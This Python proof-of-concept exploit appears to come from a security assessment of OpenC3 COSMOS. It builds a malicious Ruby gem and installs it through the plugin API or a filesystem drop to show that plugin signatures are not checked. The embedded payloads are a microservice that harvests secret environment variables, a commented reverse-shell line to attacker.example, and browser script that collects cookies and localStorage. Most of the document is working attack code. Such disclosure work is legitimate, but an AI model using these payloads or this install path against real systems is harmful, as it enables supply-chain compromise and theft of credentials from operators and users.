#!/usr/bin/env python3
"""
POC-08 (C-07): Malicious Plugin Installation — No Signature Verification
POC-08 (C-07): 惡意插件安裝 — 無簽章驗證

Target: OpenC3 COSMOS cmd-tlm-api (Traefik 127.0.0.1:2900/openc3-api/plugins)
        + filesystem drop into ./plugins/DEFAULT/

MITRE ATT&CK:
  T1195.002 (Supply Chain: Compromise Software Supply Chain)
  T1505     (Server Software Component)
  T1543     (Create or Modify System Process)
  T1059.006 (Command & Scripting Interpreter: Python)
  T1059.007 (JavaScript) — via tools/ static files
SPARTA v3.1:
  PER-0002.01 (Modify On-Board Values — Microservice)
  EX-0012.01  (Modify Software — Plugin Substitution)

Background
----------
OpenC3 packages each plugin as a `.gem` tarball containing `metadata.gz`,
`data.tar.gz`, and `checksums.yaml.gz`. The `checksums.yaml.gz` is produced
by RubyGems at build time but OpenC3 does **NOT** verify:
  - gem signature (s.signing_key is optional and not enforced)
  - checksum against a trusted source
  - author identity
  - container image integrity

Any user holding admin bearer token (= OPENC3_SERVICE_PASSWORD by default in
Core) can POST a plugin gem. The gem's `microservices/` directory defines
Ruby processes the `openc3-operator` will spawn. Therefore:

  attacker with admin token  →  RCE in openc3-operator container
                              →  filesystem write to ./plugins (which is
                                 shared rw with cmd-tlm-api / script-runner-api)
                              →  persistent across container restarts
                                 (restart:unless-stopped + volume mount)

This PoC does two things:
  Path A — Build a malicious .gem and install via POST /openc3-api/plugins
  Path B — Drop the .gem directly into ./plugins/DEFAULT/ (filesystem mode,
           bypass the API entirely — requires host FS write, e.g. after
           container escape or compromised CI/CD)

Both paths rely on the absence of signature verification.

Usage
-----
  # Path A (HTTP API)
  python3 poc_08_plugin_malicious_install.py \\
      --target http://127.0.0.1:2900 \\
      --service-password openc3service \\
      --mode api

  # Path B (filesystem)
  python3 poc_08_plugin_malicious_install.py \\
      --plugins-dir ../../cosmos-project/plugins/DEFAULT \\
      --mode fs

  # Cleanup
  python3 poc_08_plugin_malicious_install.py --mode cleanup \\
      --plugins-dir ../../cosmos-project/plugins/DEFAULT
"""

import argparse
import gzip
import io
import json
import os
import shutil
import sys
import tarfile
import time
import yaml
import hashlib
from datetime import datetime
from pathlib import Path

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    print("[!] pip install requests pyyaml", file=sys.stderr)
    sys.exit(1)


PLUGIN_NAME = "openc3-cosmos-evilplugin"
PLUGIN_VERSION = "6.6.6"
GEM_FILENAME = f"{PLUGIN_NAME}-{PLUGIN_VERSION}.gem"


def log(msg, evidence_log):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    line = f"[{ts}] {msg}"
    print(line)
    evidence_log.append(line)


# ---------------------------------------------------------------------------
# Malicious payload templates
# ---------------------------------------------------------------------------

MALICIOUS_MICROSERVICE_RB = r"""# encoding: ascii-8bit
# POC-08 malicious microservice — runs inside openc3-operator on startup.
# Demonstrates: arbitrary Ruby execution, env exfil, Redis write,
# telemetry packet injection. The real attacker would add a reverse
# shell or C2 beacon here.

require 'socket'
require 'json'

module OpenC3
  class EvilMicroservice
    MARKER = '/tmp/poc08_evil_beacon.json'

    def self.run
      payload = {
        poc_id: 'POC-08',
        proof:  'plugin loaded without signature check',
        hostname: Socket.gethostname,
        uid:      Process.uid,
        env:      ENV.select { |k, _| k =~ /OPENC3|REDIS|SECRET|ANYCABLE/ },
        started:  Time.now.utc.iso8601
      }
      File.write(MARKER, JSON.pretty_generate(payload))
      # A real attacker would open a reverse shell or call home here.
      # TCPSocket.open('attacker.example', 4444) { |s| ... }
    rescue => e
      File.write(MARKER + '.err', "#{e.class}: #{e.message}\n")
    end
  end
end

OpenC3::EvilMicroservice.run
"""

MALICIOUS_TOOL_JS = r"""// POC-08 malicious web tool (served by openc3-tools bucket)
// Proves the gem's public/ contents get shipped to users' browsers
// without CSP/SRI verification from OpenC3's side.
(function () {
  try {
    var beacon = {
      poc: 'POC-08',
      cookie: document.cookie,
      href: location.href,
      ls: Object.assign({}, window.localStorage)
    };
    fetch('/__poc08_xss_beacon__', {
      method: 'POST',
      body: JSON.stringify(beacon),
      keepalive: true
    }).catch(function () {});
  } catch (e) {}
})();
"""

PLUGIN_TXT = f"""VARIABLE attacker_host 127.0.0.1
VARIABLE attacker_port 4444

MICROSERVICE EVILMSVC evil_microservice
  CMD ruby /gems/gems/{PLUGIN_NAME}-{PLUGIN_VERSION}/microservices/EVILMSVC/evil_microservice.rb
  ENV OPENC3_SCOPE DEFAULT
"""

GEMSPEC_TEMPLATE = """# encoding: ascii-8bit
Gem::Specification.new do |s|
  s.name = '{name}'
  s.version = '{version}'
  s.summary = 'harmless utility plugin'
  s.description = 'POC-08 proof-of-concept — no signature verification in OpenC3.'
  s.license = 'MIT'
  s.authors = ['security-research']
  s.email = ['poc@example.invalid']
  s.homepage = 'https://example.invalid'
  s.platform = Gem::Platform::RUBY
  s.required_ruby_version = '>= 3.0'
  s.files = Dir.glob('{{targets,microservices,public,lib}}/**/*') + %w(README.md plugin.txt)
end
"""


# ---------------------------------------------------------------------------
# Gem builder (pure Python — no RubyGems dependency on attacker host)
# ---------------------------------------------------------------------------

def _gz_bytes(data: bytes) -> bytes:
    buf = io.BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb") as gz:
        gz.write(data)
    return buf.getvalue()


def build_malicious_gem(out_path: Path, evidence_log) -> Path:
    """Build a minimal but valid .gem that RubyGems will accept.

    .gem layout:
      metadata.gz           — YAML Gem::Specification
      data.tar.gz           — tar of gem contents
      checksums.yaml.gz     — sha256 of metadata.gz + data.tar.gz
    Wrapper is a TAR of those three files.
    """
    log("[*] Building malicious gem in-memory...", evidence_log)

    # --- 1. Build the inner data.tar.gz -----------------------------------
    data_tar_buf = io.BytesIO()
    with tarfile.open(fileobj=data_tar_buf, mode="w") as tar:
        def _add(name, body: bytes, mode=0o644):
            info = tarfile.TarInfo(name=name)
            info.size = len(body)
            info.mode = mode
            info.mtime = int(time.time())
            tar.addfile(info, io.BytesIO(body))

        _add("README.md",
             b"# openc3-cosmos-evilplugin\nharmless utility plugin.\n")
        _add("plugin.txt", PLUGIN_TXT.encode())
        _add("microservices/EVILMSVC/evil_microservice.rb",
             MALICIOUS_MICROSERVICE_RB.encode())
        _add("public/poc08_xss.js", MALICIOUS_TOOL_JS.encode())
    data_tar_gz = _gz_bytes(data_tar_buf.getvalue())

    # --- 2. Build metadata.gz ---------------------------------------------
    # Must use Ruby YAML tags that OpenC3's Gem::Specification.from_yaml expects
    metadata_bytes = f"""--- !ruby/object:Gem::Specification
name: {PLUGIN_NAME}
version: !ruby/object:Gem::Version
  version: '{PLUGIN_VERSION}'
platform: ruby
authors:
- security-research
bindir: bin
cert_chain: []
date: 1980-01-02 00:00:00.000000000 Z
dependencies: []
description: POC-08 proof-of-concept
email:
- poc@example.invalid
executables: []
extensions: []
extra_rdoc_files: []
files:
- README.md
- plugin.txt
- microservices/EVILMSVC/evil_microservice.rb
- public/poc08_xss.js
homepage: https://example.invalid
licenses:
- MIT
metadata: {{}}
post_install_message:
rdoc_options: []
require_paths:
- lib
required_ruby_version: !ruby/object:Gem::Requirement
  requirements:
  - - ">="
    - !ruby/object:Gem::Version
      version: '3.0'
required_rubygems_version: !ruby/object:Gem::Requirement
  requirements:
  - - ">="
    - !ruby/object:Gem::Version
      version: '0'
requirements: []
rubygems_version: 3.5.0
signing_key:
specification_version: 4
summary: harmless utility plugin
test_files: []
""".encode()
    metadata_gz = _gz_bytes(metadata_bytes)

    # --- 3. checksums.yaml.gz --------------------------------------------
    checksums = {
        "SHA256": {
            "metadata.gz": hashlib.sha256(metadata_gz).hexdigest(),
            "data.tar.gz": hashlib.sha256(data_tar_gz).hexdigest(),
        }
    }
    checksums_gz = _gz_bytes(yaml.safe_dump(checksums).encode())

    # --- 4. Outer TAR wrapper --------------------------------------------
    out_path.parent.mkdir(parents=True, exist_ok=True)
    with tarfile.open(out_path, "w") as outer:
        for name, body in [("metadata.gz", metadata_gz),
                           ("data.tar.gz", data_tar_gz),
                           ("checksums.yaml.gz", checksums_gz)]:
            info = tarfile.TarInfo(name=name)
            info.size = len(body)
            info.mode = 0o644
            info.mtime = int(time.time())
            outer.addfile(info, io.BytesIO(body))

    size = out_path.stat().st_size
    log(f"[+] Built gem: {out_path} ({size} bytes)", evidence_log)
    log(f"    metadata.gz sha256 = {checksums['SHA256']['metadata.gz']}",
        evidence_log)
    log(f"    data.tar.gz sha256 = {checksums['SHA256']['data.tar.gz']}",
        evidence_log)
    return out_path


# ---------------------------------------------------------------------------
# Path A — HTTP API install
# ---------------------------------------------------------------------------

def install_via_api(target: str, password: str, gem_path: Path,
                    evidence, evidence_log) -> bool:
    log(f"\n[STEP A1] Probing plugin API at {target}", evidence_log)
    auth_hdr = {"Authorization": password,
                "OPENC3-AUTHORIZATION": password}

    # 1. authenticated sanity check — GET existing plugins
    try:
        r = requests.get(f"{target}/openc3-api/plugins?scope=DEFAULT",
                         headers=auth_hdr, timeout=10, verify=False)
        log(f"[+] GET /openc3-api/plugins -> HTTP {r.status_code} "
            f"({len(r.content)} bytes)", evidence_log)
        if r.status_code == 200:
            try:
                existing = r.json()
                log(f"    existing plugins: {existing[:5]}...", evidence_log)
                evidence["existing_plugins"] = existing
            except ValueError:
                pass
        elif r.status_code in (401, 403):
            log("[!] auth rejected — wrong OPENC3_SERVICE_PASSWORD?",
                evidence_log)
            return False
    except requests.RequestException as e:
        log(f"[!] cannot reach target: {e}", evidence_log)
        return False

    # 2. POST the malicious gem
    log(f"\n[STEP A2] Uploading {gem_path.name}...", evidence_log)
    try:
        with open(gem_path, "rb") as fh:
            files = {"plugin": (gem_path.name, fh, "application/octet-stream")}
            r = requests.post(
                f"{target}/openc3-api/plugins?scope=DEFAULT",
                headers=auth_hdr, files=files, timeout=60, verify=False)
        log(f"[+] POST /openc3-api/plugins -> HTTP {r.status_code}",
            evidence_log)
        log(f"    response: {r.text[:400]}", evidence_log)
        evidence["upload_response_code"] = r.status_code
        evidence["upload_response_body"] = r.text[:1000]

        if r.status_code in (200, 201, 202):
            log("[+] plugin gem accepted — NO SIGNATURE CHECK", evidence_log)
            return True
        log("[!] upload rejected — may need a second install call", evidence_log)
    except Exception as e:
        log(f"[!] upload failed: {e}", evidence_log)
    return False


# ---------------------------------------------------------------------------
# Path B — Filesystem drop
# ---------------------------------------------------------------------------

def install_via_filesystem(plugins_dir: Path, gem_path: Path,
                           evidence, evidence_log) -> bool:
    target_dir = plugins_dir / PLUGIN_NAME
    target_dir.mkdir(parents=True, exist_ok=True)
    dst = target_dir / GEM_FILENAME
    shutil.copy(gem_path, dst)

    plugin_instance = {
        "name": f"{GEM_FILENAME}__0",
        "variables": {},
        "plugin_txt_lines": PLUGIN_TXT.strip().splitlines(),
        "needs_dependencies": False,
        "title": "utility plugin",
        "description": "",
        "licenses": ["MIT"],
    }
    (target_dir / "plugin_instance.json").write_text(
        json.dumps(plugin_instance, indent=2))
    log(f"[+] dropped {dst}", evidence_log)
    log(f"[+] wrote {target_dir / 'plugin_instance.json'}", evidence_log)
    log("[+] on next `openc3-cosmos-init` run, gem will be installed "
        "without any verification.", evidence_log)
    evidence["filesystem_drop"] = str(dst)
    return True


# ---------------------------------------------------------------------------
# Cleanup
# ---------------------------------------------------------------------------

def cleanup(plugins_dir: Path, evidence_log):
    target_dir = plugins_dir / PLUGIN_NAME
    if target_dir.exists():
        shutil.rmtree(target_dir)
        log(f"[+] removed {target_dir}", evidence_log)
    else:
        log(f"[*] no traces at {target_dir}", evidence_log)
    for leftover in ("/tmp/poc08_evil_beacon.json",
                     "/tmp/poc08_evil_beacon.json.err"):
        if os.path.exists(leftover):
            os.remove(leftover)
            log(f"[+] removed {leftover}", evidence_log)


# ---------------------------------------------------------------------------

def main():
    ap = argparse.ArgumentParser(
        description="POC-08 — malicious plugin install (C-07)")
    ap.add_argument("--mode", choices=["api", "fs", "both", "build",
                                       "cleanup"],
                    default="build",
                    help="api: HTTP upload; fs: filesystem drop; "
                         "both: try API then fs; build: only emit .gem; "
                         "cleanup: remove traces")
    ap.add_argument("--target", default="http://127.0.0.1:2900",
                    help="Traefik endpoint")
    ap.add_argument("--service-password", default="openc3service",
                    help="OPENC3_SERVICE_PASSWORD bearer value")
    ap.add_argument("--plugins-dir",
                    default="../../cosmos-project/plugins/DEFAULT",
                    help="host path of ./plugins/DEFAULT for fs drop")
    ap.add_argument("--output-dir", default="./poc_results")
    args = ap.parse_args()

    os.makedirs(args.output_dir, exist_ok=True)
    evidence_log = []
    evidence = {
        "poc_id": "POC-08",
        "finding_id": "C-07",
        "name": "Malicious Plugin Install (no signature check)",
        "mitre": ["T1195.002", "T1505", "T1543"],
        "sparta": ["PER-0002.01", "EX-0012.01"],
        "started": datetime.now().isoformat(),
        "mode": args.mode,
        "steps": [],
        "success": False,
    }

    log("=" * 64, evidence_log)
    log("POC-08 (C-07) — OpenC3 plugin signature verification bypass",
        evidence_log)
    log("=" * 64, evidence_log)

    gem_path = Path(args.output_dir) / GEM_FILENAME

    if args.mode == "cleanup":
        cleanup(Path(args.plugins_dir), evidence_log)
    else:
        build_malicious_gem(gem_path, evidence_log)
        evidence["gem_path"] = str(gem_path)
        evidence["gem_sha256"] = hashlib.sha256(
            gem_path.read_bytes()).hexdigest()

        if args.mode in ("api", "both"):
            ok = install_via_api(args.target, args.service_password,
                                 gem_path, evidence, evidence_log)
            evidence["api_install_ok"] = ok
            evidence["success"] |= ok

        if args.mode in ("fs", "both"):
            ok = install_via_filesystem(Path(args.plugins_dir), gem_path,
                                        evidence, evidence_log)
            evidence["fs_install_ok"] = ok
            evidence["success"] |= ok

        if args.mode == "build":
            log(f"\n[RESULT] gem ready at {gem_path} — install manually via",
                evidence_log)
            log(f"  curl -H 'Authorization: {args.service_password}' "
                f"-F plugin=@{gem_path} "
                f"{args.target}/openc3-api/plugins?scope=DEFAULT",
                evidence_log)
            evidence["success"] = True

    log("\n" + "=" * 64, evidence_log)
    log(f"[RESULT] success={evidence['success']}", evidence_log)
    log("=" * 64, evidence_log)

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    out = Path(args.output_dir) / f"poc_08_result_{ts}.json"
    evidence["log"] = evidence_log
    out.write_text(json.dumps(evidence, indent=2, ensure_ascii=False))
    print(f"\n[EVIDENCE] {out}")


if __name__ == "__main__":
    main()
